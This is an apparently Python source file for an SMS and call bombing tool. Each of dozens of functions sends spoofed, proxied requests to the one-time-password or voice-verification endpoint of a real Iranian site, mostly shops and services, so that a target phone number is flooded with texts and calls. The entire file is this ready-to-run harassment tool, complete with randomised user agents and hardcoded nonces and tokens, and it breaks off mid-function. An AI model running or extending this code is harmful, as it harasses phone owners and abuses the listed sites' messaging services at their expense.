    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '203','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://ashraafi.com','referer': 'https://ashraafi.com/login-register/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}

    post(proxies=proxies, url="https://ashraafi.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)

@handler.sms_api
def bandarazad(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=ec10ccb02a&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digregcode=%2B98&digits_reg_mail=0{num}&digits_reg_password=fuckYOU&dig_otp=&code=&dig_reg_mail=&dig_nounce=ec10ccb02a"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '276','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://bandarazad.com','referer': 'https://bandarazad.com/?login=true&page=1&redirect_to=https%3A%2F%2Fbandarazad.com%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://bandarazad.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
                        

@handler.sms_api
def bazidone(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo={num}&csrf=c0f5d0dcf2&login=1&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&mobmail=0{num}&dig_otp=&digits_login_remember_me=1&dig_nounce=c0f5d0dcf2"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '229','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://bazidone.com','referer': 'https://bazidone.com/?login=true&page=1&redirect_to=https%3A%2F%2Fbazidone.com%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://bazidone.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def bigtoys(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=94cf3ad9a4&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digits_reg_name=%D8%A8%DB%8C%D8%A8%D9%84%DB%8C%D9%84&digregcode=%2B98&digits_reg_mail=0{num}&digregscode2=%2B98&mobmail2=&digits_reg_password=&dig_otp=&code=&dig_reg_mail=&dig_nounce=94cf3ad9a4"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '351','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://www.bigtoys.ir','referer': 'https://www.bigtoys.ir/?login=true&back=home&page=1','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.bigtoys.ir/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def bitex24(num, proxies):
    HEADER = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','lang': 'null','origin': 'https://admin.bitex24.com','referer': 'https://admin.bitex24.com/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-site','user-agent': generate_user_agent(os="win")}
    get(proxies=proxies, url=f"https://bitex24.com/api/v1/auth/sendSms?mobile=0{num}&dial_code=0", headers=HEADER)
        
@handler.sms_api
def candoosms(num, proxies):
    n4 = f"action=send_sms&phone=0{num}"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '33','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://www.candoosms.com','referer': 'https://www.candoosms.com/signup/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.candoosms.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def farsgraphic(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo={num}&csrf=79a35b4aa3&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digits_reg_name=%D9%86%DB%8C%D9%85%D9%86%D9%85%D9%85%D9%86%DB%8C%D8%B3&digits_reg_lastname=%D9%85%D9%86%D8%B3%DB%8C%D8%B2%D8%AA%D9%86&digregscode2=%2B98&mobmail2=&digregcode=%2B98&digits_reg_mail={num}&dig_otp=&code=&dig_reg_mail=&dig_nounce=79a35b4aa3"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '413','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://farsgraphic.com','referer': 'https://farsgraphic.com/?login=true&page=1&redirect_to=https%3A%2F%2Ffarsgraphic.com%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://farsgraphic.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def glite(num, proxies):
    n4 = f"action=logini_first&login=0{num}"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '37','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://www.glite.ir','referer': 'https://www.glite.ir/user-login/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.glite.ir/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def hemat(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=d33076d828&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digregscode2=%2B98&mobmail2=&digregcode=%2B98&digits_reg_mail=0{num}&digits_reg_password=mahyar125&dig_otp=&code=&dig_reg_mail=&dig_nounce=d33076d828"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '307','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://shop.hemat-elec.ir','referer': 'https://shop.hemat-elec.ir/?login=true&page=1&redirect_to=https%3A%2F%2Fshop.hemat-elec.ir%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://shop.hemat-elec.ir/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def kodakamoz(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=18551366bc&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digits_reg_lastname=%D9%84%D8%A8%D8%A8%DB%8C%DB%8C%D8%A8%D8%AB%D9%82%D8%AD&digits_reg_displayname=%D8%A8%D8%A8%D8%A8%DB%8C%D8%B1%D8%A8%D9%84%D9%84%DB%8C%D8%A8%D9%84&digregscode2=%2B98&mobmail2=&digregcode=%2B98&digits_reg_mail=0{num}&digits_reg_password=&digits_reg_avansbirthdate=2003-03-21&jalali_digits_reg_avansbirthdate1867119037=1382-01-01&dig_otp=&code=&dig_reg_mail=&dig_nounce=18551366bc"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '554','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://www.kodakamoz.com','referer': 'https://www.kodakamoz.com/?login=true&page=1&redirect_to=https%3A%2F%2Fwww.kodakamoz.com%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.kodakamoz.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def mipersia(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=2d39af0a72&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digregcode=%2B98&digits_reg_mail=0{num}&digregscode2=%2B98&mobmail2=&dig_otp=&code=&dig_reg_mail=&dig_nounce=2d39af0a72"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '277','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98','origin': 'https://www.mipersia.com','referer': 'https://www.mipersia.com/?login=true&page=1&redirect_to=https%3A%2F%2Fwww.mipersia.com%2F','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.mipersia.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def novibook(num, proxies):
    n4 = f"phone=0{num}"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '26','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'language=fa; currency=RLS','origin': 'https://novinbook.com','referer': 'https://novinbook.com/index.php?route=account/phone','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://novinbook.com/index.php?route=account/phone",data=n4, headers=rhead)
            
@handler.sms_api
def offch(num, proxies):
    n4 = {"username":"0"+num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://api.offch.com/auth/otp",json=n4, headers=rhead)

@handler.sms_api
def sabziman(num, proxies):
    n4 = f"action=newphoneexist&phonenumber=0{num}"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '44','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://sabziman.com','referer': 'https://sabziman.com/%D8%B3%D9%88%D8%A7%D9%84%D8%A7%D8%AA-%D9%85%D8%AA%D8%AF%D8%A7%D9%88%D9%84/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://sabziman.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)

@handler.sms_api
def tajtehran(num, proxies):
    n4 = f"mobile=0{num}&password=mamad1234"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '37','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://tajtehran.com','referer': 'https://tajtehran.com/','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://tajtehran.com/RegisterRequest",data=n4, headers=rhead)

@handler.call_api
def mrbilitcall(num, proxies):
    get(proxies=proxies, url=f'https://auth.mrbilit.com/api/Token/send/byCall?mobile=0{num}',
    )    

@handler.call_api
def tezolmarket(num, proxies):
    persian = get(f"https://api.codebazan.ir/adad/?text={num}").json()
    get('https://www.tezolmarket.com/Account/Login',
            f'PhoneNumber=۰{persian["result"]["fa"]}&SendCodeProcedure=1')

@handler.call_api
def gap(num, proxies):
    get(proxies=proxies, url=f'https://core.gap.im/v1/user/resendCode.json?mobile=%2B98{num}&type=IVR')

@handler.call_api
def novinbook(num, proxies):
    post(proxies=proxies, url="https://novinbook.com/index.php?route=account/phone",data=f"phone=0{num}&call=yes",headers={'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '26','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'language=fa; currency=RLS','origin': 'https://novinbook.com','referer': 'https://novinbook.com/index.php?route=account/phone','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'})

@handler.call_api
def azki(num, proxies):
    get(proxies=proxies, url=f"https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code?phoneNumber=0{num}", headers={'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','device': 'web','deviceid': '6','referer': 'https://www.azki.com/','sec-ch-ua': '"Google Chrome";v="105", "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'user-name': 'null','user-token': '2ub07qJQnuG7w1NtXMifm1JeKnKSJzBKnIosaF0FnM8mVfwWAAV4Ae9cMu3JxskL'})

@handler.call_api
def trip(num, proxies):
    rhead = {"content-type": "application/json;charset=UTF-8","sec-ch-ua": "\"Chromium\";v=\"110\", \"Not A(Brand\";v=\"24\", \"Google Chrome\";v=\"110\"","accept": "application/json, text/plain, */*","accept-language": "fa-IR","user-agent": generate_user_agent(os="android"),"sec-ch-ua-platform": "\"Android\"","origin": "https://www.trip.ir","sec-fetch-site": "same-site","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://www.trip.ir/","accept-encoding": "gzip, deflate, br","host": "gateway.trip.ir"}
    #Call&sms

    post(proxies=proxies, url="https://gateway.trip.ir/api/registers", headers=rhead, json={"CellPhone":"0"+num})
    post(proxies=proxies, url="https://gateway.trip.ir/api/Totp", headers=rhead, json={"PhoneNumber": "0"+num})

@handler.call_api
def paklean(num, proxies):
    n4 = {"username": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://client.api.paklean.com/user/resendVoiceCode", json=n4, headers=rhead)

@handler.call_api
def ragham(num, proxies):
    n4 = {"phone": "+98"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://web.raghamapp.com/api/users/code",json=n4, headers=rhead)
    
    # ==================== CONTINUATION: NEW OTP FUNCTIONS ====================

# Achareh
@handler.sms_api
def achareh(num, proxies):
    post(proxies=proxies, url="https://api.achareh.co/v2/accounts/login/",
         json={"phone": "98" + num},
         headers={"User-Agent": generate_user_agent()})

# Zigap
@handler.sms_api
def zigap(num, proxies):
    post(proxies=proxies, url="https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp",
         json={"phoneNumber": "+98" + num},
         headers={"User-Agent": generate_user_agent()})

# Jabama (alternative endpoint)
@handler.sms_api
def jabama(num, proxies):
    post(proxies=proxies, url="https://gw.jabama.com/api/v4/account/send-code",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Bikoplus
@handler.sms_api
def bikoplus(num, proxies):
    post(proxies=proxies, url="https://bikoplus.com/account/check-phone-number",
         json={"phoneNumber": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Tap33 Biker (role BIKER)
@handler.sms_api
def tap33biker(num, proxies):
    post(proxies=proxies, url="https://tap33.me/api/v2/user",
         json={"credential": {"phoneNumber": "0" + num, "role": "BIKER"}},
         headers={"User-Agent": generate_user_agent()})

# Tapsi Driver (role DRIVER)
@handler.sms_api
def tapsidriver(num, proxies):
    post(proxies=proxies, url="https://api.tapsi.ir/api/v2.2/user",
         json={"credential": {"phoneNumber": "0" + num, "role": "DRIVER"}, "otpOption": "SMS"},
         headers={"User-Agent": generate_user_agent()})

# Sheypoor V10
@handler.sms_api
def sheypoor(num, proxies):
    post(proxies=proxies, url="https://www.sheypoor.com/api/v10.0.0/auth/send",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Portal.ir
@handler.sms_api
def portalir(num, proxies):
    post(proxies=proxies, url="https://www.portal.ir/site/api/v1/user/otp",
         json={"mobile": "0" + num, "template_id": 11111111, "type": "etc", "category": "etc", "name": " "},
         headers={"User-Agent": generate_user_agent()})

# TechnoLife (GraphQL)
@handler.sms_api
def technolife(num, proxies):
    query = """
    mutation check_customer_exists($username: String ,$repeat:Boolean){
      check_customer_exists(username: $username , repeat:$repeat){
        result
        request_id
      }
    }
    """
    post(proxies=proxies, url="https://www.technolife.ir/shop",
         json={"query": query, "variables": {"username": "0" + num}, "g-recaptcha-response": ""},
         headers={"User-Agent": generate_user_agent()})

# Basalam Auth
@handler.sms_api
def basalam_auth(num, proxies):
    post(proxies=proxies, url="https://auth.basalam.com/otp-request",
         json={"mobile": "0" + num, "client_id": 11},
         headers={"User-Agent": generate_user_agent()})

# Sibche
@handler.sms_api
def sibche(num, proxies):
    post(proxies=proxies, url="https://api.sibche.com/profile/sendCode",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Shavaz
@handler.sms_api
def shavaz(num, proxies):
    post(proxies=proxies, url="https://apiwebsite.shavaz.com/Auth/SendConfirmCode",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Digikalajet Voice (call version)
@handler.call_api
def digikalajet_voice(num, proxies):
    post(proxies=proxies, url="https://api.digikalajet.ir/user/login-register/voice-call/",
         json={"phone": "0" + num, "g-recaptcha-response": ""},
         headers={"User-Agent": generate_user_agent()})

# Digikala Forgot Password (sends OTP)
@handler.sms_api
def digikala_forgot(num, proxies):
    post(proxies=proxies, url="https://api.digikala.com/v1/user/forgot/check/",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Sms.ir
@handler.sms_api
def sms_ir(num, proxies):
    post(proxies=proxies, url="https://appapi.sms.ir/api/app/auth/sign-up/verification-code",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Mootanroo
@handler.sms_api
def mootanroo(num, proxies):
    post(proxies=proxies, url="https://api.mootanroo.com/api/v3/auth/send-otp",
         json={"PhoneNumber": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Tebinja
@handler.sms_api
def tebinja(num, proxies):
    post(proxies=proxies, url="https://www.tebinja.com/api/v1/users",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MyDigiPay
@handler.sms_api
def mydigipay(num, proxies):
    post(proxies=proxies, url="https://app.mydigipay.com/digipay/api/users/send-sms",
         json={"cellNumber": "0" + num, "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f", "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}},
         headers={"User-Agent": generate_user_agent()})

# Janebi
@handler.sms_api
def janebi(num, proxies):
    post(proxies=proxies, url="https://janebi.com/signin?do",
         data={"resend": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# 4hair
@handler.sms_api
def fourhair(num, proxies):
    post(proxies=proxies, url="https://4hair.ir/user/login.php",
         data={"num": "0" + num, "ok": ""},
         headers={"User-Agent": generate_user_agent()})

# iGame
@handler.sms_api
def igame(num, proxies):
    post(proxies=proxies, url="https://igame.ir/api/play/otp/send",
         json={"phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# TWsms
@handler.sms_api
def twsms(num, proxies):
    post(proxies=proxies, url="https://twsms.ir/client/register.php",
         data={"mobile": "0" + num, "agree": "agree", "sendsms": "1"},
         headers={"User-Agent": generate_user_agent()})

# BaradaranToy
@handler.sms_api
def baradarantoy(num, proxies):
    post(proxies=proxies, url="https://baradarantoy.ir/send_confirm_sms_ajax.php",
         data={"user_tel": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# KavirMotor
@handler.sms_api
def kavirmotor(num, proxies):
    post(proxies=proxies, url="https://kavirmotor.com/sms/send",
         json={"phoneNumber": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Chechilas
@handler.sms_api
def chechilas(num, proxies):
    post(proxies=proxies, url="https://chechilas.com/user/login",
         data={"mob": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Searchii
@handler.sms_api
def searchii(num, proxies):
    post(proxies=proxies, url="https://searchii.ir//controler//phone_otp.php",
         data={"mobile_number": "0" + num, "action": "send_otp", "login": "user"},
         headers={"User-Agent": generate_user_agent()})

# Badparak
@handler.sms_api
def badparak(num, proxies):
    post(proxies=proxies, url="https://badparak.com/register/request_verification_code",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# HermesKala
@handler.sms_api
def hermeskala(num, proxies):
    post(proxies=proxies, url="https://hermeskala.com//login/send_vcode",
         json={"mobile_number": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ElinorBoutique
@handler.sms_api
def elinor(num, proxies):
    post(proxies=proxies, url="https://api.elinorboutique.com/v1/customer/register-login",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# AtlasMode
@handler.sms_api
def atlasmode(num, proxies):
    post(proxies=proxies, url="https://api.atlasmode.ir/v1/customer/register-login?version=new2",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# PooshakShoniz
@handler.sms_api
def pooshakshoniz(num, proxies):
    post(proxies=proxies, url="https://api.pooshakshoniz.com/v1/customer/register-login?version=new1",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Ubike
@handler.sms_api
def ubike(num, proxies):
    post(proxies=proxies, url="https://ubike.ir/index.php?route=extension/module/websky_otp/send_code",
         data={"telephone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Benedito
@handler.sms_api
def benedito(num, proxies):
    post(proxies=proxies, url="https://api.benedito.ir/v1/customer/register-login?version=new1",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Rubeston
@handler.sms_api
def rubeston(num, proxies):
    post(proxies=proxies, url="https://www.rubeston.com/api/customers/login-register",
         json={"mobile": "0" + num, "step": "1"},
         headers={"User-Agent": generate_user_agent()})

# PrimaShop
@handler.sms_api
def primashop(num, proxies):
    post(proxies=proxies, url="https://primashop.ir/index.php?route=extension/module/websky_otp/send_code",
         data={"telephone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# PayaGym
@handler.sms_api
def payagym(num, proxies):
    post(proxies=proxies, url="https://payagym.com/wp-admin/admin-ajax.php",
         data={"mobile": "0" + num, "action": "kerasno_proform_register_inline_send"},
         headers={"User-Agent": generate_user_agent()})

# Bartarinha
@handler.sms_api
def bartarinha(num, proxies):
    post(proxies=proxies, url="https://bartarinha.com/Advertisement/Users/RequestLoginMobile",
         data={"mobileNo": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ManoShahr
@handler.sms_api
def manoshahr(num, proxies):
    post(proxies=proxies, url="https://manoshahr.ir/jq.php",
         data={"mobile": "0" + num, "class_name": "public_login", "function_name": "sendCode"},
         headers={"User-Agent": generate_user_agent()})

# NalinoCo
@handler.sms_api
def nalinoco(num, proxies):
    post(proxies=proxies, url="https://www.nalinoco.com/api/customers/login-register",
         json={"mobile": "0" + num, "step": "1"},
         headers={"User-Agent": generate_user_agent()})

# Hiss
@handler.sms_api
def hiss(num, proxies):
    post(proxies=proxies, url="https://hiss.ir/wp-admin/admin-ajax.php",
         data={"phone_email": "0" + num, "action": "bakala_send_code"},
         headers={"User-Agent": generate_user_agent()})

# Tahrir-Online
@handler.sms_api
def tahrir(num, proxies):
    post(proxies=proxies, url="https://tahrir-online.ir/wp-admin/admin-ajax.php",
         data={"phone": num, "action": "mobix_send_otp_code"},
         headers={"User-Agent": generate_user_agent()})

# MartDay
@handler.sms_api
def martday(num, proxies):
    post(proxies=proxies, url="https://martday.ir/api/customer/member/register/",
         data={"email": "0" + num, "accept_term": "on"},
         headers={"User-Agent": generate_user_agent()})

# Paaakar
@handler.sms_api
def paaakar(num, proxies):
    post(proxies=proxies, url="https://api.paaakar.com/v1/customer/register-login?version=new1",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ElectraStore
@handler.sms_api
def electrastore(num, proxies):
    post(proxies=proxies, url="https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code",
         data={"telephone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# AtrinElec
@handler.sms_api
def atrinelec(num, proxies):
    post(proxies=proxies, url="https://www.atrinelec.com/ajax/SendSmsVerfiyCode",
         data={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# KetabWeb
@handler.sms_api
def ketabweb(num, proxies):
    post(proxies=proxies, url="https://ketabweb.com/login/?usernameCheck=1",
         data={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Dastaneman
@handler.sms_api
def dastaneman(num, proxies):
    post(proxies=proxies, url="https://dastaneman.com/User/SendCode",
         data={"mobile": "0098" + num},
         headers={"User-Agent": generate_user_agent()})

# 80w
@handler.sms_api
def eightyw(num, proxies):
    post(proxies=proxies, url="https://80w.ir/wp-admin/admin-ajax.php",
         data={"login": "0" + num, "action": "logini_first"},
         headers={"User-Agent": generate_user_agent()})

# NoavarPub
@handler.sms_api
def noavarpub(num, proxies):
    post(proxies=proxies, url="https://noavarpub.com/logins/login.php",
         data={"phone": "0" + num, "submit": "123"},
         headers={"User-Agent": generate_user_agent()})

# HovalVakil
@handler.sms_api
def hovalvakil(num, proxies):
    get(proxies=proxies, url=f"https://api.hovalvakil.com/api/User/SendConfirmCode?userName={num}",
        headers={"User-Agent": generate_user_agent()})

# DigiGhate
@handler.sms_api
def digighate(num, proxies):
    get(proxies=proxies, url=f"https://api.digighate.com/v2/public/code?phone={num}",
        headers={"User-Agent": generate_user_agent()})

# AzarbadBook
@handler.sms_api
def azarbadbook(num, proxies):
    post(proxies=proxies, url="https://azarbadbook.ir/ajax/login_j_ajax_ver/",
         data={"phone": num},
         headers={"User-Agent": generate_user_agent()})

# KanoonBook
@handler.sms_api
def kanoonbook(num, proxies):
    post(proxies=proxies, url="https://www.kanoonbook.ir/store/customer_otp",
         data={"customer_username": num, "task": "customer_phone"},
         headers={"User-Agent": generate_user_agent()})

# CheshmandazKetab
@handler.sms_api
def cheshmandaz(num, proxies):
    post(proxies=proxies, url="https://www.cheshmandazketab.ir/Register",
         data={"phone": "0" + num, "login": "1"},
         headers={"User-Agent": generate_user_agent()})

# Ketab.ir
@handler.sms_api
def ketab_ir(num, proxies):
